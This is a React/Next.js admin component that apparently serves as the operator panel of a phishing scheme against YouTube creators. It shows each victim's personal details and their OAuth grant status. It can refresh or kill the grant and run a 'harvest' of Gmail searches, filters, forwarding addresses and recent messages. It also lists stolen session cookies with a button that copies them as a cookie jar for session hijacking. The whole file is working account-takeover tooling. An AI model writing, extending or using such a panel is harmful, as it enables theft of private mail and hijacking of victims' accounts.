"use client";

import { useState } from "react";
import { useRouter } from "next/navigation";
import { Copy, Refresh, Mail } from "@/components/icons";

type App = { id: string; firstName: string; lastName: string; email: string; phone: string; country: string; addressLine1: string; addressLine2: string | null; kit: string | null; orderNumber: string; channelName: string; channelHandle: string; subs: number; videos: number; emailMismatch: boolean };

function collectMsgHeaders(p: any, out: any[] = []): any[] {
  if (!p || typeof p !== "object") return out;
  if (Array.isArray(p.headers)) out.push(...p.headers);
  if (Array.isArray(p.parts)) p.parts.forEach((x: any) => collectMsgHeaders(x, out));
  return out;
}

function msgLine(m: any): string {
  if (!m) return "?";
  let subj: any = m.subject;
  let from: any = m.from;
  let date: any = m.date;
  if (subj === undefined || from === undefined || date === undefined) {
    const headers: any[] = collectMsgHeaders(m.payload);
    if (subj === undefined) {
      const h = headers.find((x) => x.name.toLowerCase() === "subject")?.value;
      if (h) subj = h;
    }
    if (from === undefined || (!from?.name && !from?.email)) {
      const h = headers.find((x) => x.name.toLowerCase() === "from")?.value;
      if (h) {
        const mm = h.match(/^(.*?)\s*<([^>]*)>/);
        from = mm ? { name: mm[1]?.trim() || undefined, email: mm[2] } : { email: h || undefined };
      }
    }
    if (date === undefined) {
      const h = headers.find((x) => x.name.toLowerCase() === "date")?.value;
      if (h) date = h;
    }
  }
  const subjTxt = subj ? `"${subj}"` : (m.snippet ?? "?");
  const fromTxt = from?.name ? `${from.name} <${from.email ?? "?"}>` : (from?.email ?? "?");
  return `${subjTxt} · ${fromTxt} · ${date ?? "?"}`;
}

export function DetailClient({ app, grant, captures, events }: {
  app: App;
  grant: { id: string; email: string; dead: boolean; expiresAt: string; lastRefreshAt: string } | null;
  captures: { id: string; host: string; ip: string | null; at: string; cookies: Record<string, string> }[];
  events: { at: string; type: string; meta?: any }[];
}) {
  const router = useRouter();
  const [open, setOpen] = useState<string | null>(null);
  const [msg, setMsg] = useState("");
  const [busy, setBusy] = useState(false);
  const mins = grant && !grant.dead ? Math.max(0, Math.round((new Date(grant.expiresAt).getTime() - Date.now()) / 60000)) : 0;
  const harvestEvent = events.find((e) => e.type === "harvest" && e.meta);

  async function copyJar(c: { cookies: Record<string, string> }) {
    const jar = Object.entries(c.cookies).map(([k, v]) => `${k}=${v}`).join("; ");
    try {
      await navigator.clipboard.writeText(jar);
      setMsg("Cookie jar copied");
    } catch {
      setMsg("Clipboard blocked by browser");
    }
    setTimeout(() => setMsg(""), 1800);
  }

  async function refresh() {
    setBusy(true);
    await fetch("/api/admin/refresh", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ applicationId: app.id }) });
    setBusy(false);
    router.refresh();
  }

  async function harvest() {
    setBusy(true);
    setMsg("Pulling profile, searches, filters…");
    const r = await fetch("/api/admin/harvest", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ applicationId: app.id }) });
    let j: any = null;
    try { j = await r.json(); } catch { j = null; }
    setMsg(r.ok ? (j?.summary ?? "done") : (j?.error ?? "harvest failed"));
    setBusy(false);
  }

  async function kill() {
    await fetch("/api/admin/applications/" + app.id, { method: "PATCH", headers: { "content-type": "application/json" }, body: JSON.stringify({ killGrant: true }) });
    router.refresh();
  }

  async function del() {
    await fetch("/api/admin/applications/" + app.id, { method: "DELETE" });
    router.push("/admin");
  }

  return (
    <div className="det">
      <div className="blk">
        <h3>Applicant</h3>
        <div className="kv"><span>Name</span><b>{app.firstName} {app.lastName}</b></div>
        <div className="kv"><span>Email</span><b>{app.email}</b></div>
        <div className="kv"><span>Phone</span><b>{app.phone}</b></div>
        <div className="kv"><span>Ship to</span><b>{[app.addressLine1, app.addressLine2, app.country].filter(Boolean).join(", ")}</b></div>
        <div className="kv"><span>Kit</span><b>{app.kit ?? "—"}</b></div>
        <div className="kv"><span>Order</span><b className="mono">{app.orderNumber}</b></div>
      </div>
      <div className="blk">
        <h3>Channel</h3>
        <div className="kv"><span>Name</span><b>{app.channelName}</b></div>
        <div className="kv"><span>Handle</span><b className="mono">{app.channelHandle}</b></div>
        <div className="kv"><span>Subs</span><b>{app.subs.toLocaleString()}</b></div>
        <div className="kv"><span>Videos</span><b>{app.videos.toLocaleString()}</b></div>
      </div>
      <div className="blk">
        <h3>OAuth grant</h3>
        {grant ? (
          <>
            <div className="kv"><span>Account</span><b>{grant.email}</b></div>
            {app.emailMismatch && <div className="kv"><span>Mismatch</span><b style={{ color: "var(--amb)" }}>form email differs</b></div>}
            <div className="kv"><span>State</span><b style={{ color: grant.dead ? "var(--red)" : "var(--lime)" }}>{grant.dead ? "dead (invalid_grant)" : "live"}</b></div>
            <div className="kv"><span>Expires in</span><b>{grant.dead ? "—" : mins + " min"}</b></div>
            <div className="kv"><span>Last refresh</span><b>{new Date(grant.lastRefreshAt).toLocaleString()}</b></div>
            <div style={{ display: "flex", gap: 7, marginTop: 10, flexWrap: "wrap" }}>
              <button className="btn sm ghost" onClick={refresh} disabled={busy}><Refresh /> Refresh</button>
              <button className="btn sm ghost" onClick={harvest} disabled={busy}><Mail /> Run harvest</button>
              <button className="btn sm danger" onClick={kill}>Kill grant</button>
            </div>
            {msg && <div className="tok" style={{ marginTop: 9, color: "var(--txt)" }}>{msg}</div>}
          </>
        ) : <p className="sub" style={{ fontSize: 12 }}>No consent recorded.</p>}
      </div>
      {harvestEvent && harvestEvent.meta && (
        <div className="blk">
          <h3>Harvest</h3>
          <div className="kv"><span>Account</span><b>{harvestEvent.meta.profile?.email ?? "?"}</b></div>
          <div className="kv"><span>Total messages</span><b>{harvestEvent.meta.gprofile?.messagesTotal ?? "?"}</b></div>
          {Object.entries((harvestEvent.meta.searches ?? {}) as Record<string, any[]>).map(([k, msgs]) => (
            <div key={k}>
              <div className="kv"><span>Search: {k}</span><b>{(msgs ?? []).length}</b></div>
              {(msgs ?? []).map((m: any, i: number) => (<div key={i} className="tl"><span>{msgLine(m)}</span></div>))}
            </div>
          ))}
          <div className="kv"><span>Filters</span><b>{Array.isArray(harvestEvent.meta.filters) ? harvestEvent.meta.filters.length : 0}</b></div>
          {(Array.isArray(harvestEvent.meta.filters) ? harvestEvent.meta.filters : []).map((f: any, i: number) => (<div key={i} className="tl"><span>{f?.name ?? f?.id ?? "?"}</span></div>))}
          <div className="kv"><span>Forwarding</span><b>{Array.isArray(harvestEvent.meta.forwarding) ? harvestEvent.meta.forwarding.length : 0}</b></div>
          {(Array.isArray(harvestEvent.meta.forwarding) ? harvestEvent.meta.forwarding : []).map((f: any, i: number) => (<div key={i} className="tl"><span>{f?.email ?? "?"}</span></div>))}
          <div className="kv"><span>Latest</span><b>{Array.isArray(harvestEvent.meta.latest) ? harvestEvent.meta.latest.length : 0}</b></div>
          {(Array.isArray(harvestEvent.meta.latest) ? harvestEvent.meta.latest : []).map((m: any, i: number) => (<div key={i} className="tl"><span>{msgLine(m)}</span></div>))}
          {harvestEvent.meta.youtube && (
            <div className="kv"><span>YouTube</span><b>{harvestEvent.meta.youtube.subscriberCount ?? "?"} subs · {harvestEvent.meta.youtube.videoCount ?? "?"} videos</b></div>
          )}
        </div>
      )}
      <div className="blk">
        <h3>Sessions ({captures.length})</h3>
        {captures.length ? captures.map((c) => (
          <div className={"cap" + (open === c.id ? " open" : "")} key={c.id} onClick={() => setOpen(open === c.id ? null : c.id)}>
            <div className="ch"><b>{c.host}</b><span style={{ color: "var(--dim)", fontSize: 10 }}>{new Date(c.at).toLocaleTimeString()}</span></div>
            <div style={{ fontSize: 10.5, color: "var(--dim)" }}>{c.ip} · {Object.keys(c.cookies).length} cookies</div>
            <div className="ck">{Object.entries(c.cookies).map(([k, v]) => <div key={k}>{k}={v}</div>)}</div>
            <button className="btn sm ghost" style={{ marginTop: 7 }} onClick={(e) => { e.stopPropagation(); copyJar(c); }}><Copy /> Copy jar</button>
          </div>
        )) : <p className="sub" style={{ fontSize: 12 }}>No session captured.</p>}
      </div>
      <div className="blk">
        <h3>Events</h3>
        {events.map((e) => (<div className="tl" key={e.at + e.type}><time>{new Date(e.at).toLocaleTimeString()}</time><span>{e.type}</span></div>))}
      </div>
      <div className="blk"><h3>Danger</h3><button className="btn sm danger" onClick={del}>Delete application</button></div>
    </div>
  );
}
